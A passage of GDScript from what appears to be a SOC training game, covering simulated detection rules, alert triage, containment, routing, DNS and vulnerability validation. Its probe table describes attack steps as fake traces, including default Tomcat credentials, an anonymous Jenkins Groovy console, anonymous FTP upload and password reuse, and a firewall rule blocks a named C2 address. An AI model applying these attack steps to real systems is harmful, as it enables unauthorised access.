func _rule_matches(rule: Dictionary, entry: Dictionary) -> bool:
	var source := String(rule.get("source", ""))
	if source != "" and source != "Any" and String(entry.get("source", "")) != source:
		return false
	var event_id := int(rule.get("event_id", 0))
	if event_id != 0 and int(entry.get("event_id", 0)) != event_id:
		return false
	var needle := String(rule.get("match", "")).to_lower()
	if needle != "" and not String(entry.get("message", "")).to_lower().contains(needle):
		return false
	return true

# A test runs the rule over the whole log, which is what the SOC page shows:
# the evidence the rule would see, not the count since the session opened.
func test_detection_rule(id: String) -> int:
	var rule := detection_rule(id)
	if rule.is_empty():
		return 0
	var count := 0
	for raw in event_log:
		if _rule_matches(rule, raw as Dictionary):
			count += 1
	return count

# Runs on every appended event. Hits are kept as minute stamps so the window is
# a real condition, not a label: an old hit falls out and the rule goes quiet.
func _evaluate_detection(entry: Dictionary) -> void:
	if not session_ready:
		return
	_build_detection()
	var now := int(shift_minutes)
	for raw in detection_rules:
		var rule: Dictionary = raw
		if not bool(rule.get("enabled", true)):
			continue
		if not _rule_matches(rule, entry):
			continue
		var stamps: Array = rule.get("stamps", [])
		var kept: Array = []
		var window := int(rule.get("window", 30))
		for stamp in stamps:
			if now - int(stamp) <= window:
				kept.append(int(stamp))
		kept.append(now)
		rule["stamps"] = kept
		if kept.size() < int(rule.get("threshold", 1)):
			continue
		if bool(rule.get("fired", false)):
			continue
		rule["fired"] = true
		if bool(rule.get("suppressed", false)):
			continue
		var title := "Detection: " + String(rule.get("name", rule.get("id", "")))
		alerts.push_front(_alert(sim_clock_text(), title, String(rule.get("severity", "Medium")), String(entry.get("source", "")), String(entry.get("computer", "")), "New"))
		_index_alerts()
		push_notification("Detection rule fired", title + " · " + str(kept.size()) + " events in " + str(window) + " minutes.", "SOC Sentinel")

# --- Conditional events -------------------------------------------------
# A pack may write an event that waits for the player: a condition (time, alert
# triaged, host isolated, service stopped, account changed, objective done, a
# log line) and an effect (mail, alert, packet, log). One evaluator runs from
# the action that completes the condition, so no second scheduler exists.
const EVENT_CONDITIONS := ["time", "alert_triaged", "host_isolated", "ip_blocked", "service_stopped", "account_changed", "objective_done", "event"]
const EVENT_EFFECTS := ["mail", "alert", "packet", "log"]
var incident_events: Array = []
var _events_ready := false
var _events_busy := false

func _build_incident_events() -> void:
	if _events_ready:
		return
	_events_ready = true
	for raw in (pack_value("events", []) as Array):
		var event: Dictionary = (raw as Dictionary).duplicate(true)
		event["fired"] = false
		incident_events.append(event)

func conditional_event_rows() -> Array:
	_build_incident_events()
	return incident_events.duplicate(true)

func conditional_event_fired(id: String) -> bool:
	_build_incident_events()
	for raw in incident_events:
		var event: Dictionary = raw
		if String(event.get("id", "")) == id:
			return bool(event.get("fired", false))
	return false

func evaluate_incident_events(kind: String, context: Dictionary = {}) -> int:
	return _check_incident_events(kind, context)

func _check_incident_events(kind: String, context: Dictionary) -> int:
	if not session_ready or _events_busy:
		return 0
	_build_incident_events()
	var fired := 0
	for raw in incident_events:
		var event: Dictionary = raw
		if bool(event.get("fired", false)):
			continue
		var when: Dictionary = event.get("when", {})
		if not _event_condition_met(when, kind, context):
			continue
		if when.has("min_open_alerts") and open_alert_count() < int(when["min_open_alerts"]):
			continue
		event["fired"] = true
		fired += 1
		_apply_incident_effect(String(event.get("id", "")), event.get("effect", {}))
	return fired

func _event_condition_met(when: Dictionary, kind: String, context: Dictionary) -> bool:
	var condition := String(when.get("condition", ""))
	if condition != kind:
		return false
	match condition:
		"time":
			return shift_minutes >= float(when.get("minute", 0))
		"alert_triaged":
			return not when.has("status") or String(when["status"]) == String(context.get("status", ""))
		"host_isolated":
			return not when.has("host") or String(when["host"]).to_lower() == String(context.get("host", "")).to_lower()
		"ip_blocked":
			return not when.has("ip") or String(when["ip"]) == String(context.get("ip", ""))
		"service_stopped":
			if not when.has("service") or String(when["service"]) != String(context.get("service", "")):
				return false
			return bool(when.get("running", false)) == bool(context.get("running", false))
		"account_changed":
			return not when.has("account") or String(when["account"]) == String(context.get("account", ""))
		"objective_done":
			if int(when.get("index", -1)) >= 0 and int(when["index"]) != int(context.get("index", -1)):
				return false
			return not when.has("task") or String(when["task"]) == String(context.get("task", ""))
		"event":
			var entry: Dictionary = context.get("entry", {})
			if entry.is_empty():
				return false
			if when.has("source") and String(when["source"]) != String(entry.get("source", "")):
				return false
			if int(when.get("event_id", 0)) != 0 and int(when["event_id"]) != int(entry.get("event_id", 0)):
				return false
			if when.has("match") and not String(entry.get("message", "")).to_lower().contains(String(when["match"]).to_lower()):
				return false
			return true
	return false

func _apply_incident_effect(id: String, effect: Dictionary) -> void:
	_events_busy = true
	var kind := String(effect.get("kind", ""))
	match kind:
		"mail":
			mail.push_front({
				"id": "m-ev-" + id,
				"from": String(effect.get("from", "SOC shift lead")),
				"address": String(effect.get("address", "soc@vanta.security")),
				"subject": String(effect.get("subject", "Follow-up on the incident")),
				"when": sim_clock_text(),
				"unread": true,
				"body": String(effect.get("body", "")),
				"attachments": [],
			})
			push_notification("New mail", String(effect.get("subject", "Follow-up on the incident")), "Mail")
		"alert":
			alerts.push_front(_alert(sim_clock_text(), String(effect.get("title", "Follow-up alert")), String(effect.get("severity", "High")), String(effect.get("source", "SOC")), String(effect.get("destination", machine_name)), "New"))
			_index_alerts()
		"packet":
			record_traffic(String(effect.get("src", local_ip)), String(effect.get("dst", "203.0.113.1")), String(effect.get("protocol", "TCP")), String(effect.get("info", "Follow-up traffic")), 0, int(effect.get("dst_port", 443)))
		"log":
			log_event(String(effect.get("source", "SOC")), int(effect.get("event_id", 9100)), String(effect.get("level", "Information")), machine_name, String(effect.get("message", "A scheduled event ran.")))
	if kind != "log":
		log_event("SOC", 9100, "Information", machine_name, "Follow-up event ran: " + id + " (" + kind + ").")
	_events_busy = false

func alert_by_id(id: String) -> Dictionary:
	_build_cyber()
	for a in alerts:
		if String(a.get("id", "")) == id:
			return a
	return {}

func alert_rows(status: String = "All", search: String = "") -> Array:
	_build_cyber()
	var needle := search.strip_edges().to_lower()
	var out: Array = []
	for a in alerts:
		if status != "All" and String(a["status"]) != status:
			continue
		if needle != "":
			var hay := ("%s %s %s %s" % [a["title"], a["source"], a["destination"], a["status"]]).to_lower()
			if not hay.contains(needle):
				continue
		out.append(a)
	return out

func triage_alert(id: String, status: String, owner: String = "") -> bool:
	var alert := alert_by_id(id)
	if alert.is_empty() or not ALERT_STATUSES.has(status):
		return false
	alert_status[id] = status
	alert["status"] = status
	if owner != "":
		alert_owner[id] = owner
		alert["owner"] = owner
	elif status != "New" and String(alert.get("owner", "")) == "":
		alert_owner[id] = session_user()
		alert["owner"] = session_user()
	log_event("SOC", 9002, "Warning" if status == "Blocked" else "Information", machine_name, "Alert " + id + " (" + String(alert["title"]) + ") moved to " + status + ".")
	_check_incident_events("alert_triaged", {"id": id, "status": status})
	if status == "Closed" or status == "Blocked":
		_incident_step("triage")
	if status == "Closed" or status == "Blocked":
		push_notification("Alert " + status.to_lower(), String(alert["title"]) + " · " + String(alert["source"]) + " → " + String(alert["destination"]), "SOC Sentinel")
	return true

func is_ip_blocked(ip: String) -> bool:
	return blocked_ips.has(ip.strip_edges())

func is_host_isolated(hostname: String) -> bool:
	return isolated_hosts.has(hostname.strip_edges().to_lower())

# Containment is a state change, not a button that says "done": it writes a
# firewall/EDR event, closes the matching alerts and shows up in the report.
func contain(kind: String, target: String) -> String:
	var value := target.strip_edges()
	if value == "":
		return "Choose a target first."
	if kind == "ip":
		if is_ip_blocked(value):
			return value + " is already blocked at dmz-fw-01."
		blocked_ips.append(value)
		log_event("Firewall", 5157, "Warning", "dmz-fw-01", "Block rule installed: all traffic to and from " + value + " is denied.", true)
		if CASE_INDICATORS.has(value):
			campaign["handled"] = true
		for a in alerts:
			if String(a["source"]) == value or String(a["destination"]) == value:
				if String(a["status"]) != "Closed":
					triage_alert(String(a["id"]), "Blocked")
		containment_log.append({"kind": "ip", "target": value, "when": sim_clock_text(), "by": session_user()})
		evidence_changed.emit()
		_incident_step("block")
		_check_incident_events("ip_blocked", {"ip": value})
		return value + " blocked at dmz-fw-01."
	if kind == "host":
		var host := host_by_name(value)
		if host.is_empty():
			return "No host named " + value + " on the network."
		var name := String(host["hostname"])
		if is_host_isolated(name):
			return name + " is already isolated from the network."
		isolated_hosts.append(name.to_lower())
		log_event("EDR", 1117, "Critical", machine_name, "Network isolation applied to " + name + " (" + String(host["ip"]) + ") by " + session_user() + ". Only the management channel stays open.", true)
		containment_log.append({"kind": "host", "target": name, "when": sim_clock_text(), "by": session_user()})
		evidence_changed.emit()
		_incident_step("isolate")
		_check_incident_events("host_isolated", {"host": name})
		return name + " isolated from the network."
	return "Unknown containment action."

# --- Network segmentation ------------------------------------------------
# A pack can put a range behind a jump host. The route is checked by the
# terminal, so "the staging database" is a path the player builds, not a list
# row they can click from the desk.
func route_problem(from_ip: String, to_ip: String) -> String:
	for raw in (pack_value("segments", []) as Array):
		var segment: Dictionary = raw
		var cidr := String(segment.get("cidr", ""))
		if cidr == "" or not ip_in_cidr(to_ip, cidr):
			continue
		if ip_in_cidr(from_ip, cidr):
			return ""
		var host := host_by_ip(from_ip)
		var via: Array = segment.get("via", [])
		var name := String(host.get("hostname", ""))
		if not via.is_empty() and (via.has(name) or via.has(from_ip)):
			return ""
		if via.is_empty():
			return "no route to host " + to_ip + " (" + cidr + " is a separate segment)"
		return "no route to host " + to_ip + " (" + cidr + " is reached through " + ", ".join(PackedStringArray(via)) + ")"
	# A route leaves through the table the host actually has, so a host with no
	# route to the range is refused by the same code the map draws.
	var choice := route_choice(from_ip, to_ip)
	return String(choice.get("problem", ""))

func segment_via(cidr: String) -> String:
	for raw in (pack_value("segments", []) as Array):
		var segment: Dictionary = raw
		if String(segment.get("cidr", "")) == cidr:
			var via: Array = segment.get("via", [])
			return String(via[0]) if not via.is_empty() else ""
	return ""

func ip_in_cidr(ip: String, cidr: String) -> bool:
	var parts := cidr.split("/")
	var base := parts[0].strip_edges()
	var bits := int(parts[1]) if parts.size() > 1 else 32
	var a := ip.split(".")
	var b := base.split(".")
	if a.size() != 4 or b.size() != 4:
		return false
	var ip_num := 0
	var base_num := 0
	for i in range(4):
		ip_num = ip_num * 256 + int(a[i])
		base_num = base_num * 256 + int(b[i])
	var mask := 0 if bits <= 0 else (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF
	return (ip_num & mask) == (base_num & mask)

# --- Topology, discovery, DNS and routing -------------------------------
# Everything the map and nslookup show comes from this block. It reads the
# hosts, subnets and segments the rest of the machine already uses, so the
# picture and the terminal cannot disagree.

const DNS_TYPES := ["A", "CNAME", "MX", "TXT"]

func desk_subnet() -> String:
	for raw in net_subnets:
		var subnet: Dictionary = raw
		var cidr := String(subnet.get("cidr", ""))
		if cidr != "" and ip_in_cidr(local_ip, cidr):
			return cidr
	return ""

func is_discovered(ip: String) -> bool:
	var host := host_by_ip(ip)
	if host.is_empty():
		return false
	if discovered_ips.has(ip):
		return true
	return String(host.get("subnet", "")) == desk_subnet()

# A discovery run is state, not a message: the hosts it reaches stay known for
# the rest of the shift and in the save.
func discover_subnet(cidr: String) -> int:
	_build_cyber()
	if cidr == "":
		return 0
	var fresh := 0
	for raw in hosts:
		var host: Dictionary = raw
		var ip := String(host["ip"])
		if not ip_in_cidr(ip, cidr):
			continue
		if is_discovered(ip):
			continue
		discovered_ips.append(ip)
		fresh += 1
	if fresh > 0:
		log_event("Network", 1006, "Information", machine_name, "Discovery found " + str(fresh) + " new host(s) on " + cidr + ".", true)
		evidence_changed.emit()
	return fresh

# The host that routes for a range: a gateway, firewall or router in it.
func segment_router(cidr: String) -> Dictionary:
	for raw in hosts:
		var host: Dictionary = raw
		if String(host.get("subnet", "")) != cidr:
			continue
		var role := String(host.get("role", "")).to_lower()
		if role.contains("gateway") or role.contains("firewall") or role.contains("router"):
			return host
	return {}

func _segment_gateway(cidr: String) -> String:
	for raw in net_subnets:
		var subnet: Dictionary = raw
		if String(subnet.get("cidr", "")) == cidr:
			return String(subnet.get("gateway", ""))
	return ""

# Two sources: the interfaces the host really has (on-link, default) and a
# pack's own rows, so a world can add or hide a route without new code.
func route_table(host_ref: String) -> Array:
	_build_cyber()
	var host := host_by_name(host_ref)
	if host.is_empty():
		host = host_by_ip(host_ref)
	var own := String(host.get("subnet", ""))
	var rows: Array = []
	if own != "":
		rows.append({"network": own, "gateway": "On-link", "interface": "Ethernet", "metric": 0, "state": "up", "via": ""})
	for raw in net_subnets:
		var subnet: Dictionary = raw
		var cidr := String(subnet.get("cidr", ""))
		if cidr == "" or cidr == own:
			continue
		var via := segment_via(cidr)
		rows.append({
			"network": cidr,
			"gateway": String(subnet.get("gateway", "")),
			"interface": "Ethernet",
			"metric": 25 if via != "" else 10,
			"state": "jump" if via != "" else "up",
			"via": via,
		})
	var default_gateway := _segment_gateway(own)
	if default_gateway != "":
		rows.append({"network": "0.0.0.0/0", "gateway": default_gateway, "interface": "Ethernet", "metric": 50, "state": "up", "via": ""})
	var name := String(host.get("hostname", ""))
	var ip := String(host.get("ip", ""))
	for raw in (pack_value("routes", []) as Array):
		var route: Dictionary = raw
		var target := String(route.get("host", ""))
		if target != name and target != ip:
			continue
		default_gateway = String(route.get("gateway", ""))
		rows.append({
			"network": String(route.get("network", "")),
			"gateway": default_gateway if default_gateway != "" else "On-link",
			"interface": String(route.get("interface", "Ethernet")),
			"metric": int(route.get("metric", 5)),
			"state": "up",
			"via": "",
		})
	return rows

# The most specific range the pack describes that holds the address.
func internal_range(ip: String) -> String:
	var best := ""
	var best_bits := -1
	for raw in net_subnets:
		var cidr := String((raw as Dictionary).get("cidr", ""))
		if cidr == "" or not ip_in_cidr(ip, cidr):
			continue
		var bits := int(cidr.get_slice("/", 1))
		if bits > best_bits:
			best = cidr
			best_bits = bits
	return best

# Longest-prefix match, as a router does it: the most specific network wins.
# A described range is reached by its own route, never by the default route.
func route_choice(from_ip: String, to_ip: String) -> Dictionary:
	var table := route_table(from_ip)
	var best: Dictionary = {}
	var best_bits := -1
	var from_host := host_by_ip(from_ip)
	for raw in table:
		var row: Dictionary = raw
		# A jump route is only usable on the jump host itself.
		if String(row.get("state", "")) == "jump":
			var via := String(row.get("via", ""))
			if via != "" and String(from_host.get("hostname", "")) != via:
				continue
		var network := String(row.get("network", ""))
		if network == "" or not ip_in_cidr(to_ip, network):
			continue
		if network == "0.0.0.0/0" and internal_range(to_ip) != "":
			continue
		var bits := int(network.get_slice("/", 1)) if network.contains("/") else 32
		if bits > best_bits:
			best = row
			best_bits = bits
	if best.is_empty():
		return {"problem": "no route to host " + to_ip, "rows": table}
	return {"problem": "", "row": best, "rows": table}

# Segments, gateways, hosts and the links between them, with discovery and
# containment applied. The map is a reading of this, not a second model.
func topology() -> Dictionary:
	_build_cyber()
	var segments: Array = []
	var host_rows: Array = []
	var routers: Array = []
	for raw in net_subnets:
		var subnet: Dictionary = raw
		var cidr := String(subnet.get("cidr", ""))
		var router := segment_router(cidr)
		var rows: Array = []
		var known := 0
		for raw_host in hosts_on(cidr):
			var host: Dictionary = raw_host
			var ip := String(host["ip"])
			var discovered := is_discovered(ip)
			if discovered:
				known += 1
			var row := {
				"ip": ip,
				"hostname": String(host["hostname"]),
				"role": String(host.get("role", "")),
				"os": String(host.get("os", "")),
				"subnet": cidr,
				"state": String(host.get("state", "online")),
				"discovered": discovered,
				"isolated": is_host_isolated(String(host["hostname"])),
				"blocked": is_ip_blocked(ip),
				"services": open_ports(ip).size(),
				"router": not router.is_empty() and String(router["ip"]) == ip,
			}
			rows.append(row)
			host_rows.append(row)
		var gateway := String(subnet.get("gateway", ""))
		segments.append({
			"cidr": cidr,
			"name": String(subnet.get("name", cidr)),
			"gateway": gateway,
			"vlan": int(subnet.get("vlan", 0)),
			"purpose": String(subnet.get("purpose", "")),
			"router": String(router.get("hostname", "")),
			"router_ip": String(router.get("ip", "")),
			"known": known,
			"unknown": rows.size() - known,
			"hosts": rows,
			"reach": route_problem(local_ip, gateway) if gateway != "" else "",
		})
		if not router.is_empty():
			routers.append({
				"hostname": String(router["hostname"]),
				"ip": String(router["ip"]),
				"segment": cidr,
				"routes": route_table(String(router["hostname"])),
			})
	var links: Array = []
	for raw in segments:
		var seg: Dictionary = raw
		var anchor := String(seg["router_ip"]) if String(seg["router_ip"]) != "" else String(seg["gateway"])
		for raw_host in (seg["hosts"] as Array):
			var host_row: Dictionary = raw_host
			if String(host_row["ip"]) == anchor:
				continue
			var state := "up"
			if bool(host_row["isolated"]):
				state = "isolated"
			elif bool(host_row["blocked"]):
				state = "blocked"
			elif not bool(host_row["discovered"]):
				state = "unknown"
			links.append({"from": anchor, "to": String(host_row["ip"]), "kind": "host", "state": state, "reason": ""})
	# A router pairs with a router only when its own table reaches the other
	# segment; the map draws the refusal instead of a hopeful line.
	for raw_a in routers:
		var a: Dictionary = raw_a
		for raw_b in routers:
			var b: Dictionary = raw_b
			if String(a["ip"]) == String(b["ip"]) or String(a["segment"]) == String(b["segment"]):
				continue
			if String(a["ip"]) > String(b["ip"]):
				continue
			var problem := route_problem(String(a["ip"]), String(b["ip"]))
			links.append({"from": String(a["ip"]), "to": String(b["ip"]), "kind": "route", "state": "up" if problem == "" else "blocked", "reason": problem})
	# A range with no router of its own is entered through a jump host, and the
	# map names that host instead of pretending the range is local.
	for raw in segments:
		var seg2: Dictionary = raw
		if String(seg2["router_ip"]) != "" or String(seg2["reach"]) == "":
			continue
		var via_name := segment_via(String(seg2["cidr"]))
		var via_host := host_by_name(via_name)
		if via_host.is_empty():
			continue
		links.append({"from": String(via_host["ip"]), "to": String(seg2["gateway"]), "kind": "jump", "state": "jump", "reason": "via " + via_name})
	return {"segments": segments, "hosts": host_rows, "routers": routers, "links": links}

# What the map's card may do with a host. A range that no scan reached can
# only be scanned; a known host can be opened or scanned again.
func host_actions(ip: String) -> Array:
	_build_cyber()
	if host_by_ip(ip).is_empty():
		return []
	var out: Array = []
	if not is_discovered(ip):
		out.append({"id": "scan", "label": "Scan range"})
		return out
	out.append({"id": "rdp", "label": "Open desktop"})
	out.append({"id": "ssh", "label": "SSH"})
	out.append({"id": "scan", "label": "Scan range"})
	return out

# --- DNS -----------------------------------------------------------------
# The internal zone is derived from the asset list, so a new host gets a record
# for free. A pack can add zones and rows, and a stale row is allowed on
# purpose: an answer is not proof that a host is there.
func dns_zones() -> Array:
	_build_cyber()
	var zones: Dictionary = {}
	var internal: Array = []
	for raw in hosts:
		var host: Dictionary = raw
		internal.append({"name": String(host["hostname"]), "type": "A", "value": String(host["ip"]), "ttl": 3600})
	var mail_host: Dictionary = {}
	for raw in hosts:
		var host: Dictionary = raw
		if String(host.get("role", "")).to_lower().contains("mail") and mail_host.is_empty():
			mail_host = host
	if not mail_host.is_empty():
		internal.append({"name": "@", "type": "MX", "value": String(mail_host["fqdn"]), "priority": 10, "ttl": 3600})
		internal.append({"name": "@", "type": "TXT", "value": "v=spf1 mx -all", "ttl": 3600})
	zones[domain.to_lower()] = internal
	for raw in (pack_value("dns", []) as Array):
		var entry: Dictionary = raw
		var zone_name := String(entry.get("zone", "")).to_lower()
		if zone_name == "":
			continue
		var records: Array = zones.get(zone_name, [])
		for raw_record in (entry.get("records", []) as Array):
			var record: Dictionary = raw_record
			var slot := -1
			for i in range(records.size()):
				var existing: Dictionary = records[i]
				if String(existing.get("name", "")) == String(record.get("name", "")) and String(existing.get("type", "")) == String(record.get("type", "")):
					slot = i
			if slot >= 0:
				records[slot] = record.duplicate(true)
			else:
				records.append(record.duplicate(true))
		zones[zone_name] = records
	var out: Array = []
	for key in zones.keys():
		out.append({"zone": String(key), "records": zones[key]})
	out.sort_custom(_zone_before)
	return out

func _zone_before(a: Dictionary, b: Dictionary) -> bool:
	return String(a["zone"]) < String(b["zone"])

func _dns_record(records: Array, fqdn: String, zone_name: String, record_type: String) -> Dictionary:
	for raw in records:
		var record: Dictionary = raw
		if String(record.get("type", "")) != record_type:
			continue
		var name := String(record.get("name", ""))
		var full := zone_name if name == "@" else name.to_lower() + "." + zone_name
		if full == fqdn:
			return record.duplicate(true)
	return {}

# A short name is looked up inside the internal zone, a dotted name is taken as
# written. CNAME chains stop after four hops, like a resolver.
func dns_lookup(query: String, record_type: String = "A") -> Dictionary:
	var text := query.strip_edges().to_lower()
	if text == "":
		return {}
	if not text.contains("."):
		text = text + "." + domain.to_lower()
	for raw in dns_zones():
		var zone: Dictionary = raw
		var zone_name := String(zone["zone"])
		if text != zone_name and not text.ends_with("." + zone_name):
			continue
		var name := text
		for _hop in range(5):
			# An alias is followed before the address is asked for, so a CNAME
			# chain answers an A query like a resolver does.
			if record_type == "A":
				var alias := _dns_record(zone["records"], name, zone_name, "CNAME")
				if not alias.is_empty():
					name = String(alias.get("value", "")).to_lower()
					continue
			var hit := _dns_record(zone["records"], name, zone_name, record_type)
			if hit.is_empty():
				break
			hit["zone"] = zone_name
			hit["query"] = text
			return hit
	return {}

func dns_zone_rows(zone_name: String) -> Array:
	for raw in dns_zones():
		var zone: Dictionary = raw
		if String(zone["zone"]) == zone_name.to_lower():
			return zone["records"]
	return []

# --- Live remediation ----------------------------------------------------
# A config change on a host changes the finding. The scanner reads the status,
# so the fix a player writes over SSH is the same fix the report sees.
func remediate_vuln(id: String) -> bool:
	var finding := vuln_by_id(id)
	if finding.is_empty() or String(finding.get("status", "")) == "Remediated":
		return false
	finding["status"] = "Remediated"
	log_event("Vulnerability", 3002, "Information", String(finding.get("hostname", "")), "Finding " + id + " remediated on the host: " + String(finding.get("title", "")) + ".", false)
	notify("Finding remediated · " + String(finding.get("title", id)))
	evidence_changed.emit()
	if not reviewed_vulns.has(id):
		review_vuln(id)
	return true

# The file a player just wrote is checked against the finding it fixes. The
# rules are generic, so a pack only has to name the exposure in its title.
func check_remote_remediation(ip: String, path: String, content: String) -> void:
	var file := path.get_file().to_lower()
	for raw in vulnerabilities:
		var finding: Dictionary = raw
		if String(finding.get("host", "")) != ip:
			continue
		if String(finding.get("status", "")) == "Remediated":
			continue
		var title := String(finding.get("title", "")).to_lower()
		var fixed := false
		if file == "tomcat-users.xml" and (title.contains("tomcat") or title.contains("default credential") or title.contains("credential")):
			fixed = not content.contains("changeme")
		elif file == "config.xml" and title.contains("jenkins"):
			fixed = content.contains("<useSecurity>true</useSecurity>")
		elif file == "sshd_config" and (title.contains("password") or title.contains("deploy key") or title.contains("ssh")):
			fixed = content.contains("PasswordAuthentication no")
		elif file == ".env" and title.contains("key"):
			fixed = not content.contains("DEPLOY_KEY")
		if fixed:
			remediate_vuln(String(finding.get("id", "")))

# Each finding has one probe that a scanner cannot fake: a port has to answer,
# the host has to be reachable, and containment has to be lifted first.
const VULN_PROBES := {
	"VANTA-001": {"label": "Sign in to the Tomcat manager as admin:changeme", "port": 8080, "trace": "POST /manager/html · 200 OK · Basic YWRtaW46Y2hhbmdlbWU= accepted"},
	"VANTA-002": {"label": "Reuse svc_backup's password over SSH and MySQL", "port": 22, "trace": "SSH auth accepted for svc_backup · same secret accepted by MySQL"},
	"VANTA-003": {"label": "Connect to MySQL from the analyst subnet", "port": 3306, "trace": "Handshake accepted from 10.20.4.17 · server ACL allows 10.20.4.0/24"},
	"VANTA-004": {"label": "Read the certificate served on 443", "port": 443, "trace": "CN=acme-cert-01 · issuer snakeoil · 12 days to expiry"},
	"VANTA-005": {"label": "Negotiate an SMB session without signing", "port": 445, "trace": "SMB2 negotiate ok · signing required = false"},
	"VANTA-006": {"label": "Open /scriptText on the Jenkins controller", "port": 8080, "trace": "GET /scriptText · 200 OK · Groovy console reached anonymously"},
	"VANTA-007": {"label": "Log in to FTP as anonymous and upload", "port": 21, "trace": "230 Login successful · STOR accepted on the root share"},
	"VANTA-008": {"label": "Read the Confluence version banner", "port": 8090, "trace": "GET /login.action · 200 OK · Confluence 7.19.6"},
}

const VULN_EVIDENCE := {
	"VANTA-001": ["t5", 0],
	"VANTA-002": ["t4", 1],
	"VANTA-003": ["t4", 1],
	"VANTA-004": ["t4", 1],
	"VANTA-005": ["t5", 1],
	"VANTA-006": ["t4", 1],
	"VANTA-007": ["t4", 1],
	"VANTA-008": ["t5", 1],
}

func vuln_by_id(id: String) -> Dictionary:
	_build_cyber()
	for v in vulnerabilities:
		if String(v["id"]) == id:
			return v
	return {}

func vuln_probe(id: String) -> Dictionary:
	var probes: Dictionary = pack_value("vuln_probes", VULN_PROBES)
	if probes.has(id):
		var probe: Dictionary = probes[id]
		return probe
	return {}

func vuln_validated(id: String) -> bool:
	if not vuln_checks.has(id):
		return false
	return bool((vuln_checks[id] as Dictionary).get("validated", false))

func validate_vuln(id: String) -> Dictionary:
	var finding := vuln_by_id(id)
	if finding.is_empty():
		return {"ok": false, "message": "No finding with that id."}
	var probe := vuln_probe(id)
	if probe.is_empty():
		return {"ok": false, "message": "This finding has no validation step."}
	var ip := String(finding["host"])
	var host := host_by_ip(ip)
	if host.is_empty():
		return {"ok": false, "message": "The host is no longer in the asset list."}
	var name := String(host["hostname"])
	if String(host.get("state", "online")) != "online":
		return {"ok": false, "message": name + " is powered off; nothing answers."}
	if is_host_isolated(name):
		return {"ok": false, "message": name + " is isolated from the network. Lift the isolation before you validate."}
	if is_ip_blocked(ip):
		return {"ok": false, "message": ip + " is blocked at the firewall, so the probe cannot connect."}
	var port := int(probe["port"])
	var listening := false
	for p in open_ports(ip):
		if int(p["port"]) == port:
			listening = true
	if not listening:
		return {"ok": false, "message": "Port %d on %s is closed; the service does not answer." % [port, name]}
	vuln_checks[id] = {"validated": true, "when": sim_clock_text(), "trace": String(probe["trace"])}
	record_traffic(local_ip, ip, "TCP", String(probe["trace"]), 0, port)
	log_event("Vulnerability", 3001, "Information", name, "Finding " + id + " validated: " + String(probe["label"]) + ".")
	return {"ok": true, "message": "Validated · " + String(probe["trace"]), "trace": String(probe["trace"])}

func confirm_vuln(id: String) -> Dictionary:
	if not vuln_validated(id):
		return {"ok": false, "message": "Validate the finding before you confirm it for the report."}
	var finding := vuln_by_id(id)
	if finding.is_empty():
		return {"ok": false, "message": "No finding with that id."}
	review_vuln(id)
	var table: Dictionary = pack_value("vuln_evidence", VULN_EVIDENCE)
	if not table.has(id):
		return {"ok": false, "message": "This finding has no evidence slot."}
	var target: Array = table[id]
	var trace := String((vuln_checks[id] as Dictionary).get("trace", ""))
	collect_evidence(String(target[0]), int(target[1]), "finding", "Confirmed: " + String(finding["title"]) + " (" + String(finding["hostname"]) + ")", "Validated in the Vulnerability Scanner · " + trace, "Vulnerability Scanner")
	return {"ok": true, "message": "Confirmed for the report."}

# Live traffic: a command the player runs appends real packets, so Packet
# Analyzer sees the scan the player just performed.
func record_traffic(src: String, dst: String, protocol: String, info: String, src_port: int = 0, dst_port: int = 0, flags: String = "0x0018") -> Dictionary:
	var next := 1
	for p in packet_capture:
		next = maxi(next, int((p as Dictionary).get("no", 0)) + 1)
	var seconds := 10.0 + float(shift_minutes) * 60.0
	var entry := _packet(next, "%.6f" % seconds, src, dst, protocol, 74 + info.length() % 120, info, src_port, dst_port, flags)
	packet_capture.append(entry)
	while packet_capture.size() > 400:
		packet_capture.pop_front()
	return entry

# --- Scan profiles -------------------------------------------------------
# A full TCP scan finds services that a polite scan never touches, and the
# firewall notices it. The hidden ports belong to the pack, so a different
# world can hide different services.
func hidden_services(ip: String) -> Array:
	var extras: Dictionary = pack_value("scan_extras", {})
	var list: Array = extras.get(ip, [])
	return list

func reveal_services(ip: String) -> int:
	var host := host_by_ip(ip)
	if host.is_empty():
		return 0
	var added := 0
	for raw in hidden_services(ip):
		var extra: Dictionary = raw
		var known := false
		for p in host["ports"]:
			if int(p["port"]) == int(extra["port"]):
				known = true
		if known:
			continue
		(host["ports"] as Array).append(extra)
		record_traffic(local_ip, ip, String(extra["protocol"]), "SYN to %d · high port answered" % int(extra["port"]), 0, int(extra["port"]), "0x0002")
		added += 1
	return added

func raise_aggressive_scan(subnet: String) -> void:
	log_event("Firewall", 5156, "Warning", "dmz-fw-01", "Full TCP scan from " + local_ip + " exceeded the IDS threshold on " + subnet + ".", true)
	alerts.push_front(_alert(sim_clock_text(), "Aggressive Scan Detected", "Medium", local_ip, subnet, "New"))
	_index_alerts()
	push_notification("SOC · scan detected", "dmz-fw-01 flagged the full TCP scan from " + local_ip + ". The queue has a new alert.", "SOC Sentinel")

# --- Local firewall rules ------------------------------------------------
var firewall_rules: Array = []

func _build_firewall() -> void:
	if not firewall_rules.is_empty():
		return
	firewall_rules = [
		{"id": "rdp-in", "name": "Remote Desktop", "direction": "Inbound", "protocol": "TCP", "port": 3389, "remote": "10.20.4.0/24", "action": "Block", "enabled": false},
		{"id": "smb-in", "name": "File and printer sharing", "direction": "Inbound", "protocol": "TCP", "port": 445, "remote": "10.20.4.0/24", "action": "Allow", "enabled": true},
		{"id": "web-out", "name": "Web browsing (HTTP)", "direction": "Outbound", "protocol": "TCP", "port": 80, "remote": "Any", "action": "Allow", "enabled": true},
		{"id": "tls-out", "name": "Web browsing (HTTPS)", "direction": "Outbound", "protocol": "TCP", "port": 443, "remote": "Any", "action": "Allow", "enabled": true},
		{"id": "smb-out", "name": "Internal file shares", "direction": "Outbound", "protocol": "TCP", "port": 445, "remote": "10.20.4.0/24", "action": "Allow", "enabled": true},
		{"id": "c2-out", "name": "Luminous Mantle indicator", "direction": "Outbound", "protocol": "TCP", "port": 443, "remote": "185.220.101.45", "action": "Block", "enabled": true},
	]

func firewall_rows() -> Array:
	_build_firewall()
	return firewall_rules

func toggle_firewall_rule(id: String, enabled: bool) -> String:
	_build_firewall()
	for raw in firewall_rules:
		var rule: Dictionary = raw
		if String(rule["id"]) != id:
			continue
		rule["enabled"] = enabled
		var state_text := "enabled" if enabled else "disabled"
